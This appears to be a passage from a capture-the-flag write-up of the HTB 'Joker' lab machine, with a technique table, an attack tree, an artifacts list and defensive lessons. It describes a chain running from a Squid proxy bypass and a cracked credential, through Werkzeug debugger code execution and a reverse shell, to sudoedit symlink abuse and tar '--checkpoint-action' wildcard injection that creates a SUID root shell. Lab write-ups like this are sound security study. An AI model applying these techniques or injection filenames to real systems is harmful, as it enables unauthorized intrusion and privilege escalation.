| Privilege Escalation | A symlink planted at a wildcard-matching, group-writable path redirects sudoedit to alekos's authorized_keys, which is overwritten with an attacker-controlled SSH key | T1548.003 |
| Discovery | A root-owned cron job is inferred from timestamped tarballs in backup/, periodically archiving development/ (writable by alekos) with a bare wildcard | T1059.004 |
| Privilege Escalation | Planted filenames --checkpoint=1 and --checkpoint-action=exec=sh [shell.sh](http://shell.sh/) hijack the root-run tar wildcard expansion, executing a payload that creates a SUID-root bash copy | T1548.001 |

## Attack Tree

```bash
HTB Joker (joker.htb)
│
├── 3128/tcp -- Squid http-proxy 3.5.12
│   └── unauthenticated CONNECT to 127.0.0.1 bypasses external ACL
│       └── 69/udp TFTP read of /etc/squid/passwords
│           └── apr1 hash cracked -> kalamari:ihateseafood
│               └── authenticated proxy access to internal Shorty app (127.0.0.1:80)
│                   └── Werkzeug debugger RCE (EVALEX + leaked secret)
│                       └── UDP reverse shell as werkzeug
│                           ├── /home/alekos/user.txt
│                           │   └── [USER FLAG]
│                           │
│                           └── sudoedit wildcard + symlink to authorized_keys
│                               └── SSH access as alekos
│                                   └── tar wildcard checkpoint-action injection (root cron)
│                                       └── SUID /tmp/rootbash
│                                           └── /root/root.txt
│                                               └── [ROOT FLAG]
```

# Artifacts

| Category | Type | Value |
| --- | --- | --- |
| Network | Target | joker.htb |
|  | Open ports | 22/tcp (OpenSSH 7.3p1), 3128/tcp (Squid 3.5.12) |
|  | Hidden service | 69/udp (tftp) |
| Credential Access | Leaked file | `/etc/squid/passwords` |
|  | Hash | `$apr1$zyzBxQYW$pL360IoLQ5Yum5SLTph.l0` |
|  | Cracked credential | `kalamari:ihateseafood` |
| Discovery | Internal app | Shorty URL shortener, `127.0.0.1:80` |
|  | App path | `/var/www/shorty/` |
|  | Server banner | Werkzeug/0.10.5-dev Python/2.7.12+ |
| Execution | Debugger secret | `SECRET` leaked in traceback HTML |
|  | Shell user | `werkzeug` |
| Privilege Escalation | Sudo rule | (alekos) NOPASSWD: sudoedit `/var/www/*/*/layout.html` |
|  | Symlink target | `/home/alekos/.ssh/authorized_keys` |
|  | Escalated user | `alekos` |
| Privilege Escalation | Cron artifact | `/home/alekos/backup/dev-<timestamp>.tar.gz` |
|  | Injection files | `--checkpoint=1`, `--checkpoint-action=exec=sh shell.sh` |
|  | SUID binary | `/tmp/rootbash` |
| Flags | User | `[REDACTED]` |
|  | Root | `[REDACTED]` |

# Lab Insights

1. A reverse proxy's access-control logic is only as strong as its weakest exception, and "localhost is trusted" is a dangerously common one. Squid's ACL here denied unauthenticated requests to the external hostname but silently permitted them to `127.0.0.1`, treating loopback destinations as implicitly safe without recognizing that a proxy sitting on the target itself turns that exception into a pivot for reaching internal-only services. (T1133)
2. Interactive debugging consoles are equivalent to a standing backdoor when left reachable in anything resembling production, because their entire purpose is handing a developer arbitrary code execution to diagnose a crash. The `Shorty` app's Werkzeug debugger, with `EVALEX` enabled and its session secret embedded directly in the error page, required no PIN brute-forcing at all, demonstrating that a debug feature's danger scales with its reachability, not its intended audience. (T1190)
3. Command-line tools that cannot distinguish a filename from an option flag turn any writable, wildcard-glob-processed directory into a privilege escalation primitive, regardless of how restrictive the filesystem permissions otherwise look. Both the `sudoedit /var/www/*/*/layout.html` rule and the root cron job's `tar cf ... *` shared this same root cause: a privileged process trusting shell-expanded input from a directory an unprivileged user controlled, first via symlink-following and then via GNU tar's `--checkpoint-action`. (T1548.001)
